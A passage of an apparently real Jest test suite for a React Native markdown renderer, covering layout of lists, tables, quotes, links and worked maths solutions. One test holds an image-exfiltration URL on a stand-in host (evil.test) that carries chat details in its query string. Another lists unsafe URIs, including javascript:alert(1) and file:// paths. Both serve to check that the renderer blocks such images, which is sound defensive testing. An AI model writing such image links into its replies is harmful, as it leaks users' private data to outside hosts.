import { StyleSheet, Text, type StyleProp, type TextStyle, type ViewStyle } from "react-native";
import { fireEvent, render, within } from "@testing-library/react-native";

import { MarkdownContent } from "@/components/markdown/MarkdownContent";
import nameLinks from "../../../../../docs/fixtures/name_links.json";
import { makeRenderRules } from "@/components/markdown/markdownRenderRules";
import { runRule } from "@/components/markdown/__tests__/support/runRule";
import {
  makeMdStyles,
  PARAGRAPH_GAP,
  STEP_LABEL_INSET,
  WORK_INDENT,
} from "@/components/markdown/markdownContentStyles";
import { Space } from "@/lib/theme/space";
import { lightTheme } from "@/lib/theme/colors";
import { Type } from "@/lib/theme/type";
import "@/lib/i18n";

// These check the English copy, so they read the real react-i18next over lib/i18n.
jest.unmock("react-i18next");

const NAME_LINK_MARKDOWN = nameLinks.markdown as { id: string; markdown: string; words: string; url: string }[];
const NAME_LINK_UNTOUCHED = nameLinks.untouched as { id: string; text: string }[];

jest.mock("@/components/markdown/LinkPreviewCard", () => {
  const { Pressable, Text } = jest.requireActual(
    "react-native",
  ) as typeof import("react-native");
  return {
    LinkPreviewCard: ({ url }: { url: string }) => (
      <Pressable
        testID="link-preview-card"
        accessibilityRole="link"
        accessibilityLabel={url}
      >
        <Text>{url}</Text>
      </Pressable>
    ),
  };
});
jest.mock("expo-web-browser", () => ({ openBrowserAsync: jest.fn() }));
jest.mock("expo-file-system/legacy", () => ({
  cacheDirectory: "file:///cache/",
  writeAsStringAsync: jest.fn(),
  EncodingType: { UTF8: "utf8" },
}));
jest.mock("@/components/markdown/WebPreviewCodeBlock", () => ({
  WebPreviewCodeBlock: "WebPreviewCodeBlock",
}));
jest.mock("@/components/rich/CircularClockBlock", () => ({
  CircularClockBlock: "CircularClockBlock",
}));
jest.mock("@/components/rich/AnswerBlock", () => ({
  AnswerBlock: "AnswerBlock",
}));
jest.mock("@/components/markdown/CodeBlock", () => {
  const { Text: RNText } = jest.requireActual("react-native");
  return {
    CodeBlock: ({ code, lang }: { code: string; lang: string }) => (
      <RNText>{`${lang}:${code}`}</RNText>
    ),
  };
});

describe("markdown render rules", () => {
  it("clamps heading4–6 to the reading size so hierarchy never inverts", () => {
    const styles = makeMdStyles(lightTheme);
    expect(StyleSheet.flatten(styles.heading3)).toMatchObject({ fontSize: 20, fontWeight: "700" });
    for (const heading of [styles.heading4, styles.heading5, styles.heading6]) {
      expect(StyleSheet.flatten(heading)).toMatchObject({
        fontSize: Type.reading.fontSize,
        fontWeight: "700",
      });
    }
  });

  it("colors ordered-list markers and gives them a fixed rail", () => {
    const styles = makeMdStyles(lightTheme);
    expect(StyleSheet.flatten(styles.ordered_list_icon)).toMatchObject({
      color: lightTheme.text,
      minWidth: 22,
      textAlign: "right",
    });
  });

  it("zeros library block padding/border on inline code", () => {
    const styles = makeMdStyles(lightTheme);
    const inline = StyleSheet.flatten(styles.code_inline) ?? {};
    expect(inline).toMatchObject({
      borderWidth: 0,
      padding: 0,
      backgroundColor: lightTheme.codeInlineBg,
      fontSize: Type.secondary.fontSize,
      paddingHorizontal: 0,
    });
    expect(inline.lineHeight).toBeUndefined();
    expect(inline.padding).not.toBe(10);
  });

  it("renders a teaching snippet in monospace on a tinted pill", async () => {
    const { getByText } = await render(
      <MarkdownContent content={'Set `name = "john"` then continue.'} />,
    );
    const snippet = getByText('name = "john"');
    const flat = StyleSheet.flatten(snippet.props.style);
    expect(flat.backgroundColor).toBe(lightTheme.codeInlineBg);
    expect(flat.fontFamily).toBe("SpaceMono");
  });

  it("forwards strong children even when the node text contains math", () => {
    const { rules } = makeRenderRules(lightTheme);
    const child = <Text key="c">keep me</Text>;
    const element = runRule(
      rules,
      "strong",
      { key: "s1", content: "keep me $x$" },
      child,
      [],
      { strong: { fontWeight: "700" } },
    );
    expect(element.props.children).toBe(child);
  });

  it("keeps bold and a newline inside a markdown blockquote", async () => {
    const md = "> To be or not to be.\n> — Shakespeare";
    const { getByText } = await render(<MarkdownContent content={md} />);
    expect(getByText(/To be or not to be/)).toBeOnTheScreen();
    expect(getByText(/Shakespeare/)).toBeOnTheScreen();
  });

  it("promotes a quoted attribution paragraph into the quote card", async () => {
    const md =
      '"Courage is the most important of all the virtues because without courage, you can\'t practice any other virtue consistently." - Maya Angelou';
    const { getByText } = await render(<MarkdownContent content={md} />);
    expect(getByText(/Courage is the most important/)).toBeOnTheScreen();
    expect(getByText("— Maya Angelou")).toBeOnTheScreen();
  });

  it("does not paint a brand-blue left stripe on a quote card", async () => {
    const md =
      "> Courage is the most important of all the virtues, because without courage you can't practice any other virtue consistently. — Maya Angelou";
    const { getByText } = await render(<MarkdownContent content={md} />);
    const author = getByText("— Maya Angelou");
    let node:
      | { parent?: unknown; props?: { style?: StyleProp<TextStyle> } }
      | undefined = author;
    let sawPrimaryAccent = false;
    while (node) {
      const flat = StyleSheet.flatten(node.props?.style);
      if (flat?.borderLeftColor === lightTheme.primary) {
        sawPrimaryAccent = true;
        break;
      }
      node = node.parent as typeof node;
    }
    expect(sawPrimaryAccent).toBe(false);
  });

  it("keeps inline bold inside a blockquote", async () => {
    const { getByText } = await render(
      <MarkdownContent content={"> hello **world**"} />,
    );
    expect(getByText("world")).toBeOnTheScreen();
  });

  it("paints a trailing verification tick green", async () => {
    const { getByText } = await render(
      <MarkdownContent content={"0 + 3 = 3 ✓"} />,
    );
    const tick = getByText("✓");
    expect(StyleSheet.flatten(tick.props.style)).toMatchObject({
      color: lightTheme.success,
    });
  });

  it("keeps a fraction verification tick attached before tall math", async () => {
    const { getByText, queryByText, toJSON } = await render(
      <MarkdownContent content={String.raw`$\frac{3}{4}=\frac{6}{8}$ ✓`} />,
    );
    const tick = getByText("✓");
    expect(StyleSheet.flatten(tick.props.style)).toMatchObject({
      color: lightTheme.success,
    });
    expect(queryByText(/\\frac|\$/)).toBeNull();
    const tree = JSON.stringify(toJSON());
    expect(tree.indexOf('"✓"')).toBeLessThan(tree.indexOf("math-text-scroll"));
  });

  it("keeps bold inline in a table cell instead of stacking", async () => {
    const md = [
      "| Feature | Value |",
      "| --- | --- |",
      "| Speed | plain **bold** more |",
    ].join("\n");
    const { getByText } = await render(<MarkdownContent content={md} />);
    const bold = getByText("bold");
    expect(bold).toBeOnTheScreen();
    const parent = bold.parent as { type?: string } | undefined;
    expect(parent?.type).not.toBe("View");
  });

  it("wraps a heading that contains bold", async () => {
    const { getByText } = await render(
      <MarkdownContent content="## Why **RevenueCat** is right" />,
    );
    expect(getByText("RevenueCat")).toBeOnTheScreen();
  });

  it("turns literal <br> in a table cell into a line break", async () => {
    const md = [
      "| Feature | Ethiopia | Kenya |",
      "| --- | --- | --- |",
      "| Famous For | Lucy fossils**<br>**Coffee | Safari<br>Runners |",
    ].join("\n");
    const { queryByText, getByText } = await render(
      <MarkdownContent content={md} />,
    );
    expect(queryByText(/<br/i)).toBeNull();
    expect(getByText(/Lucy fossils/)).toBeOnTheScreen();
    expect(getByText(/Coffee/)).toBeOnTheScreen();
  });

  it("does not paint a fill that differs from the chat background", async () => {
    const md = [
      "| Feature | Ethiopia | Kenya |",
      "| --- | --- | --- |",
      "| Capital | Addis Ababa | Nairobi |",
    ].join("\n");
    const { getByText } = await render(<MarkdownContent content={md} />);
    const fills = new Set<string>();
    const painted = [lightTheme.surface, lightTheme.surfaceAlt];
    for (const label of ["Feature", "Addis Ababa"]) {
      let node:
        | { parent?: unknown; props?: { style?: StyleProp<TextStyle> } }
        | undefined = getByText(label);
      while (node) {
        const flat = StyleSheet.flatten(node.props?.style);
        if (typeof flat?.backgroundColor === "string") {
          fills.add(flat.backgroundColor);
        }
        node = node.parent as typeof node;
      }
    }
    for (const color of painted) {
      expect(fills.has(color)).toBe(false);
    }
  });

  it("drops a stranded trailing colon after a nested-View math formula", async () => {
    // A line ending in "$...$:" with a sqrt (nested View) used to strand the
    // trailing ":" onto its own line ("random two dots" between the rule and
    // the next line). The colon is a redundant "leads to" marker once the
    // next line follows — it must not render as a lone ":".
    const { queryByText } = await render(
      <MarkdownContent
        content={String.raw`Use the product rule $\sqrt{ab}=\sqrt{a}\sqrt{b}$:`}
      />,
    );
    expect(queryByText(/^:$/)).toBeNull();
  });

  it("keeps the colon on For x = 1/2 check labels (frac is a nested View)", async () => {
    const { getByText } = await render(
      <MarkdownContent
        content={"- For $x = \\frac{1}{2}$:\n\n  $0 + 3 = 3$"}
      />,
    );
    // Preprocess tucks `:` into `$x = \frac{1}{2}:$` so the renderer does not
    // drop it as a stranded "two dots" after the stacked fraction.
    expect(getByText(":")).toBeOnTheScreen();
  });

  it("keeps nested bullets as bullets instead of inventing sequence", async () => {
    const md = `- **Powers**
  - eight squared is 64
  - eight cubed is 512`;
    const { getByText, queryByText } = await render(
      <MarkdownContent content={md} />,
    );
    expect(queryByText("1.")).toBeNull();
    expect(queryByText("2.")).toBeNull();
    expect(getByText(/eight squared is 64/)).toBeOnTheScreen();
    expect(queryByText("3.")).toBeNull();
  });

  it("gives a parent topic its disc and its sub-bullets rings", async () => {
    const md = `- **Strengths**
  - Personalized
  - Task-focused
- Pricing: Free`;
    const { getByText, getAllByTestId } = await render(
      <MarkdownContent content={md} />,
    );
    expect(getByText("Strengths")).toBeOnTheScreen();
    expect(getByText(/Personalized/)).toBeOnTheScreen();
    expect(getByText(/Pricing/)).toBeOnTheScreen();
    // A member's marker is a ring, so the two levels never look alike (2026-11-26).
    const markers = getAllByTestId("md-list-bullet").map(
      (marker) => StyleSheet.flatten((marker.props as { style?: StyleProp<ViewStyle> }).style) ?? {},
    );
    expect(markers.map((style) => style.borderWidth ?? 0)).toEqual([0, 1.5, 1.5, 0]);
  });

  it("renders a facebook fence as a post draft, not highlighted code", async () => {
    const md =
      "```facebook\nHey everyone,\n\nJust wanted to share a quick update on my healing.\n```";
    const { getByText, queryByText } = await render(
      <MarkdownContent content={md} />,
    );
    expect(queryByText(/^facebook:/)).toBeNull();
    expect(getByText(/Just wanted to share a quick update/)).toBeOnTheScreen();
    expect(getByText("Post draft · Facebook")).toBeOnTheScreen();
  });

  it("does not number a flat top-level bullet list", async () => {
    const md = `- Even number
- Composite number`;
    const { queryByText, getByText } = await render(
      <MarkdownContent content={md} />,
    );
    expect(getByText(/Even number/)).toBeOnTheScreen();
    expect(queryByText("1.")).toBeNull();
    expect(queryByText("2.")).toBeNull();
  });

  it("renders inline markdown images through the memory-disk cache", async () => {
    const tri = "data:image/png;base64,iVBORw0KGgo=";
    const { getByLabelText } = await render(
      <MarkdownContent content={`![A red triangle](${tri})`} />,
    );
    const image = getByLabelText("A red triangle");
    expect(image).toBeOnTheScreen();
    expect(image.props.source).toEqual({ uri: tri });
    expect(image.props.contentFit).toBe("contain");
    expect(image.props.cachePolicy).toBe("memory-disk");
  });

  it("loads another host's image only after a tap, naming the host first", async () => {
    const exfil = "https://evil.test/p.png?d=dentist-tuesday";
    const view = await render(
      <MarkdownContent content={`![status](${exfil})`} />,
    );
    expect(view.queryByRole("image")).toBeNull();
    const card = view.getByTestId("tap-to-load-image");
    expect(within(card).getByText("status")).toBeOnTheScreen();
    await fireEvent.press(card);
    const image = view.getByLabelText("status");
    expect(image.props.source).toEqual({ uri: exfil });
  });

  it.each([
    "http://example.com/tracker.png",
    "file:///private/secret.png",
    "content://private/secret.png",
    "javascript:alert(1)",
  ])("does not load unsafe markdown image URI %s", async (uri) => {
    const { queryByRole } = await render(
      <MarkdownContent content={`![unsafe](${uri})`} />,
    );
    expect(queryByRole("image")).toBeNull();
  });

  it("marks markdown links with the link role", async () => {
    const { getByRole } = await render(
      <MarkdownContent content={"See [the docs](https://example.com/docs)"} />,
    );
    expect(getByRole("link", { name: /the docs/ })).toBeOnTheScreen();
  });

  it("draws every link one way: one blue whatever the accent, no underline (2026-11-28, 2026-12-13)", async () => {
    const placed = "https://www.google.com/maps/search/?api=1&query=Zuni%20Caf%C3%A9%2C%20San%20Francisco";
    const { getByText } = await render(
      <MarkdownContent
        content={`1. **[Zuni Café](${placed})** — Californian\n2. See [the docs](https://example.com/docs).`}
      />,
    );
    for (const words of ["Zuni Café", "the docs"]) {
      const style = StyleSheet.flatten(getByText(words).props.style);
      expect(style).toMatchObject({ color: lightTheme.link, textDecorationLine: "none" });
    }
  });

  it("puts a list item's linked name on its own line, what it says of it under it", async () => {
    const placed = "https://www.google.com/maps/search/?api=1&query=OPA%21%2C%20Avon";
    const { getByText } = await render(
      <MarkdownContent content={`1. **[OPA!](${placed})** - Greek fare with a lively vibe.`} />,
    );
    const name = getByText("OPA!");
    const detail = getByText("Greek fare with a lively vibe.");
    // Two runs, not one: the description is no longer in the name's line.
    let run: typeof name | null = name;
    while (run && run.parent && run.parent.type === "Text") run = run.parent;
    expect(run?.queryAll((node) => node === detail)).toHaveLength(0);
  });

  it.each([
    ["a bare link", "1. [Zuni Café](https://zunicafe.com) — Californian classic."],
    ["bold inside the link", "1. [**OPA!**](https://opa.example) — Greek fare."],
    ["a paragraph", "[Zuni Café](https://zunicafe.com) — Californian classic."],
  ])("a name on its own site stays a name, never a preview card: %s", async (_what, content) => {
    const { queryByTestId, getByText } = await render(<MarkdownContent content={content} />);
    expect(queryByTestId("link-preview-card")).toBeNull();
    expect(getByText(/Zuni Café|OPA!/)).toBeOnTheScreen();
  });

  // docs/fixtures/name_links.json: a mark still in the text (the reply is streaming) is never a
  // link to tap; the server's placed link appears when the reply settles, so the phone never
  // opens an address the saved reply does not have.
  it.each(NAME_LINK_MARKDOWN.map((c) => [c.id, c] as const))(
    "%s: a marked name cannot be tapped until the server places it",
    async (_id, c) => {
      const { getByText, queryByRole } = await render(<MarkdownContent content={c.markdown} />);
      // The typographer curls the apostrophe ("Joe’s Pizza").
      expect(getByText(c.words.replace(/'/g, "\u2019"))).toBeOnTheScreen();
      expect(queryByRole("link")).toBeNull();
    },
  );

  // A mark the server will link streams in the link blue, not yet tappable (review 2 of #3043):
  // it never changes colour when the reply settles.
  it("draws a mark the server will link in the link blue, with no link to tap", async () => {
    const { getByText, queryByRole } = await render(
      <MarkdownContent content={"Try [Zuni Café](check) tonight."} />,
    );
    expect(StyleSheet.flatten(getByText("Zuni Café").props.style)).toMatchObject({ color: lightTheme.link });
    expect(queryByRole("link")).toBeNull();
  });

  // Maths and code whose brackets look like a link, and targets that are no web address,
  // draw no link (the server leaves them as written: test_reply_links.py).
  it.each(NAME_LINK_UNTOUCHED.map((c) => [c.id, c] as const))(
    "%s: no link is drawn",
    async (_id, c) => {
      const { queryByRole } = await render(<MarkdownContent content={c.text} />);
      expect(queryByRole("link")).toBeNull();
    },
  );

  it("draws a link it cannot open as its words, never a dead link", async () => {
    const { getByText, queryByRole } = await render(
      <MarkdownContent content={"See [Nopa](#) and [Zuni](zunicafe.com) tonight."} />,
    );
    expect(getByText(/Nopa/)).toBeOnTheScreen();
    expect(queryByRole("link")).toBeNull();
  });

  it("previews no search or Maps link the server placed for a name alone on its line", async () => {
    const { queryByTestId, getByText } = await render(
      <MarkdownContent content={"[Atomic Habits](https://www.google.com/search?q=Atomic%20Habits)"} />,
    );
    expect(queryByTestId("link-preview-card")).toBeNull();
    expect(getByText("Atomic Habits")).toBeOnTheScreen();
  });

  it("renders a preview card for a standalone markdown link", async () => {
    const { getByTestId } = await render(
      <MarkdownContent content={"https://example.com/docs"} />,
    );
    expect(getByTestId("link-preview-card")).toBeOnTheScreen();
  });

  it("renders a preview card for a standalone labeled markdown link", async () => {
    const { getByTestId } = await render(
      <MarkdownContent content={"[the docs](https://example.com/docs)"} />,
    );
    expect(getByTestId("link-preview-card")).toBeOnTheScreen();
  });

  it("renders a workout section as a heading with one row per line", async () => {
    const content = [
      "**Given**  ",
      "$2 x + 3 = 11$",
      "",
      "**Steps**  ",
      "$2 x = 8$ — subtract 3 from both sides  ",
      String.raw`$x = \frac{8}{2}$ — divide both sides by 2`,
    ].join("\n");
    const { getAllByTestId, getByText, queryByText } = await render(
      <MarkdownContent content={content} />,
    );
    expect(getAllByTestId("workout-section")).toHaveLength(2);
    expect(
      getAllByTestId("workout-heading").map((node) => node.props.children),
    ).toEqual(["Given"]);
    expect(
      getAllByTestId("workout-subheading").map((node) => node.props.children),
    ).toEqual(["Steps"]);
    // A stacked fraction on the last line must not pull the lines into one row.
    expect(getAllByTestId("workout-line")).toHaveLength(3);
    // Each move is a line of its own just above the maths it reached.
    const steps = getAllByTestId("workout-step");
    expect(steps).toHaveLength(2);
    expect(steps[0]!.props.children[0].props.testID).toBe("workout-move");
    expect(within(steps[0]!).getByTestId("workout-move")).toHaveTextContent(
      "subtract 3 from both sides",
    );
    expect(getByText("subtract 3 from both sides")).toBeOnTheScreen();
    expect(queryByText(/\$|\\frac/)).toBeNull();
  });

  it("rules only Given and Required, stacks the givens and names them, and boxes the answer", async () => {
    const content = [
      "**Given**  ",
      String.raw`$m = 5\ \text{kg}$  `,
      String.raw`$F = 20\ \text{N}$  `,
      String.raw`where $m$ = mass, $F$ = force`,
      "",
      "**Required**  ",
      String.raw`$a$`,
      "",
      "**Formula**  ",
      String.raw`$a = \frac{F}{m}$ — Newton's second law`,
      "",
      "**Answer**  ",
      String.raw`$a = 4\ \text{m/s}^2$`,
    ].join("\n");
    const { getAllByTestId, getByTestId, getByText, queryByTestId } =
      await render(<MarkdownContent content={content} />);
    // The headings stay at the margin. Only Given and Required sit behind a thin rule;
    // the working (heading and lines) has none, and the Answer's box needs none.
    const bodies = getAllByTestId("workout-body").map((body) =>
      StyleSheet.flatten(body.props.style),
    );
    expect(bodies).toHaveLength(4);
    expect(bodies[0]).toMatchObject({ borderLeftWidth: 2 });
    expect(bodies[1]).toMatchObject({ borderLeftWidth: 2 });
    const formula = StyleSheet.flatten(getAllByTestId("workout-section")[2]!.props.style);
    expect(formula.borderLeftWidth).toBeUndefined();
    expect(bodies[2].borderLeftWidth).toBeUndefined();
    expect(bodies[3].borderLeftWidth).toBeUndefined();
    expect(
      StyleSheet.flatten(getByTestId("workout-answer").props.style),
    ).toMatchObject({
      alignItems: "center",
    });
    // Each given is its own line, then the line naming them, in secondary ink.
    expect(queryByTestId("workout-given")).toBeNull();
    const givenLines = within(getAllByTestId("workout-body")[0]).getAllByTestId(
      "workout-line",
    );
    expect(givenLines).toHaveLength(3);
    const naming = getByText(/= force/);
    expect(StyleSheet.flatten(naming.props.style)).toMatchObject({
      color: lightTheme.textSecondary,
    });
    // Each name keeps its symbol and its meaning together: "where m = mass," then "F = force".
    const names = getAllByTestId("workout-naming");
    expect(names).toHaveLength(2);
    expect(StyleSheet.flatten(names[0].props.style)).toMatchObject({
      flexDirection: "row",
    });
    expect(names[1]).toHaveTextContent(/F\s*= force/);
    // A note is a line of its own above its maths, never at the right edge.
    expect(getByTestId("workout-move")).toHaveTextContent(/second law/);
    expect(getByText(/second law/)).toBeOnTheScreen();
    // A written-out answer sits in its own box.
    expect(
      within(getByTestId("workout-answer")).getAllByTestId("workout-line"),
    ).toHaveLength(1);
  });

  it("heads the formulas with the law's own name in a worked reply", async () => {
    const content = [
      "**Given**  ",
      String.raw`$u = 0\,\mathrm{km/h} = 0\,\mathrm{m/s}$  `,
      String.raw`$t = 8\,\mathrm{s}$`,
      "",
      "**Required**  ",
      "$a$",
      "",
      "**Constant acceleration**  ",
      "$v = u + at$  ",
      "Solve for $a$  ",
      String.raw`$a = \frac{v - u}{t}$`,
      "",
      "**Substitution**  ",
      String.raw`$a = \frac{27.7778}{8}$`,
    ].join("\n");
    const { getAllByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    expect(
      getAllByTestId("workout-heading").map((node) => node.props.children),
    ).toEqual(["Given", "Required"]);
    const subheadings = getAllByTestId("workout-subheading");
    expect(subheadings).toHaveLength(3);
    expect(subheadings[0]).toHaveTextContent("Constant acceleration");
    expect(subheadings[2]).toHaveTextContent("Substitution");
    // Solving for the unknown is a step of its own: a bold heading at the margin over the
    // rearrangement, never a grey line inside the law's working (November 2026).
    expect(subheadings[1]).toHaveTextContent(/^Solve for\s*a$/);
    const solveFor = within(subheadings[1]!).getByText(/Solve for/);
    expect(StyleSheet.flatten(solveFor.props.style).fontWeight).toBe("700");
    const [law, rearranged] = getAllByTestId("workout-body").slice(2);
    for (const body of [law!, rearranged!]) {
      const lines = within(body).getAllByTestId("workout-line");
      expect(lines).toHaveLength(1);
      expect(within(body).queryByTestId("workout-move")).toBeNull();
      expect(StyleSheet.flatten(lines[0]!.props.style).justifyContent).toBe("flex-start");
    }
  });

  it("heads the working with Solution, its formula by name", async () => {
    const content = [
      "**Given**  \n$d = 3000\\,\\mathrm{m}$",
      "**Required**  \n$v$",
      "**Solution**",
      "**Average speed formula**  \n$v = \\frac{d}{t}$",
      "**Substitution**  \n$v = \\frac{3000}{900}$",
    ].join("\n\n");
    const { getAllByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    // Two levels: Given, Required and Solution are sections; the formula under its name
    // and Substitution are headings inside Solution, their working indented under them.
    expect(
      getAllByTestId("workout-heading").map((node) => node.props.children),
    ).toEqual(["Given", "Required", "Solution"]);
    const subheadings = getAllByTestId("workout-subheading");
    expect(subheadings.map((node) => node.props.children)).toEqual([
      "Average speed formula",
      "Substitution",
    ]);
    const section = StyleSheet.flatten(getAllByTestId("workout-heading")[0]!.props.style);
    const sub = StyleSheet.flatten(subheadings[0]!.props.style);
    // Bold in the reply's ink at the margin, as the sections are (November 2026).
    expect(sub.fontWeight).toBe(section.fontWeight);
    expect(sub.color).toBe(lightTheme.assistantText);
    // Given's values stay by the margin behind their rule; a formula's lines start further
    // in, in the working column every line of maths starts in.
    const [given, , formula] = getAllByTestId("workout-body").map((node) =>
      StyleSheet.flatten(node.props.style),
    );
    const ruled =
      (given!.marginLeft as number) +
      (given!.borderLeftWidth as number) +
      (given!.paddingLeft as number);
    expect(formula!.paddingLeft).toBe(WORK_INDENT);
    expect(ruled).toBeLessThan(WORK_INDENT);
    // The formula's name is its heading, never a note beside it.
    expect(getAllByTestId("workout-body")).toHaveLength(4);
    expect(
      within(getAllByTestId("workout-body")[2]!).queryByTestId("workout-move"),
    ).toBeNull();
  });

  it.each([
    ["$v$ (speed of the car)", "(a) $v$ (speed of the car)"],
    // An older reply wrote the meaning as a move's note; it reads inline too.
    ["$v$ — speed of the car", "(a) $v$ — speed of the car"],
  ])(
    "draws what is asked on one line, its meaning beside it: %s",
    async (single, lettered) => {
      const content = [
        "**Given**  ",
        String.raw`$d = 100\,\mathrm{m}$  `,
        "where $d$ = distance",
        "",
        "**Required**  ",
        `${single}  `,
        lettered,
      ].join("\n");
      const { getAllByTestId, queryByTestId } = await render(
        <MarkdownContent content={content} />,
      );
      expect(queryByTestId("workout-note")).toBeNull();
      const asked = getAllByTestId("workout-asked");
      expect(asked).toHaveLength(2);
      expect(StyleSheet.flatten(asked[0]!.props.style)).toMatchObject({
        flexDirection: "row",
      });
      expect(StyleSheet.flatten(asked[0]!.props.style).flexWrap).toBeUndefined();
      expect(asked[0]).toHaveTextContent(/^v\s*\(speed of the car\)$/);
      expect(asked[1]).toHaveTextContent(/^\(a\)\s*v\s*\(speed of the car\)$/);
      // The Given's where-line still names its symbols in secondary ink.
      expect(getAllByTestId("workout-naming")).toHaveLength(1);
    },
  );

  it("draws nothing at the right edge in any worked line", async () => {
    const content = [
      "**Given**  ",
      String.raw`$v = 20\,\mathrm{m/s}$ — east  `,
      "where $v$ = speed",
      "",
      "**Required**  ",
      "$t$ — time",
      "",
      "**Solution**",
      "",
      "**Speed formula**  ",
      String.raw`$v = \frac{d}{t}$ — Speed  `,
      "Solve for $t$  ",
      String.raw`$t = \frac{d}{v}$`,
      "",
      "**Steps**  ",
      "$2x = 8$ — subtract 3 from both sides  ",
      "$x = 4$ — divide both sides by 2",
      "",
      "**Answer**  ",
      "$x = 4$ — the root",
    ].join("\n");
    const { toJSON, queryByTestId, getAllByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    expect(queryByTestId("workout-note")).toBeNull();
    type Node = { props?: { style?: StyleProp<TextStyle> }; children?: unknown[] | null };
    const rightAligned = (node: unknown): number => {
      if (!node || typeof node !== "object") return 0;
      const { props, children } = node as Node;
      const style = StyleSheet.flatten(props?.style) ?? {};
      const own =
        style.marginLeft === "auto" ||
        style.justifyContent === "flex-end" ||
        style.textAlign === "right" ||
        style.alignSelf === "flex-end";
      return (
        (own ? 1 : 0) +
        (children ?? []).reduce<number>((sum, child) => sum + rightAligned(child), 0)
      );
    };
    expect(rightAligned(toJSON())).toBe(0);
    // A given and what is asked read inline ("v = 20 m/s (east)", "t (time)"); every other
    // note is a line of its own, and "Solve for t" a step heading of its own.
    expect(getAllByTestId("workout-line")[0]).toHaveTextContent(/\(east\)$/);
    expect(getAllByTestId("workout-move").map((move) => move.props.testID)).toHaveLength(4);
  });

  it("starts every line of a worked solution at one left edge, on the text baseline", async () => {
    const content = [
      "**Given**  \n$d = 3000\\,\\mathrm{m}$",
      "**Solution**",
      "**Average speed formula**  \n$v = \\frac{d}{t}$",
      "**Answer**  \n$v = 3.33\\,\\mathrm{m/s}$",
    ].join("\n\n");
    const { getAllByTestId, getByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    const [given, formula] = getAllByTestId("workout-body");
    const flat = (node: { props: { style?: StyleProp<TextStyle> } }) =>
      StyleSheet.flatten(node.props.style) ?? {};
    // The formula under its name and the given above it share one left edge (a centred
    // formula over left-aligned substitution lines read as two layouts), and words and
    // maths on a line share its baseline.
    for (const body of [given!, formula!]) {
      expect(flat(within(body).getByTestId("workout-line"))).toMatchObject({
        justifyContent: "flex-start",
        alignItems: "baseline",
      });
    }
    expect(flat(getByTestId("workout-subheading")).textAlign).toBeUndefined();
    // Answer stays a section, its box outside Solution's rule.
    expect(
      getAllByTestId("workout-heading").map((node) => node.props.children),
    ).toEqual(["Given", "Solution", "Answer"]);
    expect(flat(getByTestId("workout-answer"))).toMatchObject({ alignItems: "center" });
  });

  it("rules an older reply's Find like Required", async () => {
    const content = ["**Given**  ", "$d = 5$", "", "**Find**  ", "$t$"].join(
      "\n",
    );
    const { getAllByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    expect(
      getAllByTestId("workout-heading").map((node) => node.props.children),
    ).toEqual(["Given", "Find"]);
    const bodies = getAllByTestId("workout-body").map((body) =>
      StyleSheet.flatten(body.props.style),
    );
    expect(bodies.map((body) => body.borderLeftWidth)).toEqual([2, 2]);
  });

  it("heads the formulas with the law's name in a follow-up that skips Required", async () => {
    const content = [
      "**Given**  ",
      String.raw`$F = 70\,\mathrm{N}$`,
      "",
      "**Torque**  ",
      String.raw`$\tau = Fd\sin(\theta)$`,
      "",
      "**Substitution**  ",
      String.raw`$\tau = 70 \cdot 0.4 \cdot \sin(70^\circ)$`,
    ].join("\n");
    const { getAllByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    expect(
      getAllByTestId("workout-heading").map((node) => node.props.children),
    ).toEqual(["Given"]);
    expect(
      getAllByTestId("workout-subheading").map((node) => node.props.children),
    ).toEqual(["Torque", "Substitution"]);
  });

  it("sets the parts of a question apart with a hairline, each with its own answer", async () => {
    const content = [
      "**(a) Final velocity**",
      "",
      "**Answer (a)**",
      "",
      "```answer",
      "verified: true",
      String.raw`10\,\mathrm{m/s}`,
      "```",
      "",
      "---",
      "",
      "**(b) Distance**",
      "",
      "**Answer (b)**",
      "",
      "```answer",
      "verified: true",
      String.raw`25\,\mathrm{m}`,
      "```",
    ].join("\n");
    const { toJSON, getAllByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    expect(getAllByTestId("workout-part")).toHaveLength(2);
    type Node = {
      props?: { style?: StyleProp<TextStyle> };
      children?: unknown[] | null;
    };
    const hairlines = (node: unknown): number => {
      if (!node || typeof node !== "object") return 0;
      const { props, children } = node as Node;
      const own =
        StyleSheet.flatten(props?.style)?.height === StyleSheet.hairlineWidth;
      return (
        (own ? 1 : 0) +
        (children ?? []).reduce<number>(
          (sum, child) => sum + hairlines(child),
          0,
        )
      );
    };
    expect(hairlines(toJSON())).toBe(1);
  });

  it("draws every part's working alike: part (b) after its divider is inside Solution too", async () => {
    // The server's reply shape: part (b)'s prose sits after part (a)'s answer card, with no
    // **Given** of its own. Its formula heading used to draw as a bold section heading.
    const content = [
      "**Given**  ",
      String.raw`$d_1 = 100\,\mathrm{m}$`,
      "",
      "**Required**  ",
      "$v$ (speed)",
      "",
      "**Solution**",
      "",
      "**(a) A car goes 100 m in 5 s. Find its speed.**",
      "",
      "**Speed formula**  ",
      String.raw`$v = \frac{d}{t}$`,
      "",
      "**Substitution**  ",
      String.raw`$v = \frac{100}{5}$`,
      String.raw`$v = 20\,\mathrm{m/s}$`,
      "",
      "**Answer (a)**",
      "",
      "```answer",
      "verified: true",
      String.raw`20\,\mathrm{m/s}`,
      "```",
      "",
      "---",
      "",
      "**(b) A train goes 300 m in 10 s. Find its speed.**",
      "",
      "**Speed formula**  ",
      String.raw`$v = \frac{d}{t}$`,
      "",
      "**Substitution**  ",
      String.raw`$v = \frac{300}{10}$`,
      String.raw`$v = 30\,\mathrm{m/s}$`,
      "",
      "**Answer (b)**",
      "",
      "```answer",
      "verified: true",
      String.raw`30\,\mathrm{m/s}`,
      "```",
    ].join("\n");
    const { getAllByTestId } = await render(<MarkdownContent content={content} />);
    expect(getAllByTestId("workout-part")).toHaveLength(2);
    expect(
      getAllByTestId("workout-heading").map((node) => node.props.children),
    ).toEqual(["Given", "Required", "Solution"]);
    const subheadings = getAllByTestId("workout-subheading");
    expect(subheadings.map((node) => node.props.children)).toEqual([
      "Speed formula",
      "Substitution",
      "Speed formula",
      "Substitution",
    ]);
    const flat = (node: { props: { style?: StyleProp<TextStyle> } }) =>
      StyleSheet.flatten(node.props.style) ?? {};
    // Each part's formula heading is the same bold sub-heading…
    expect(flat(subheadings[2]!)).toEqual(flat(subheadings[0]!));
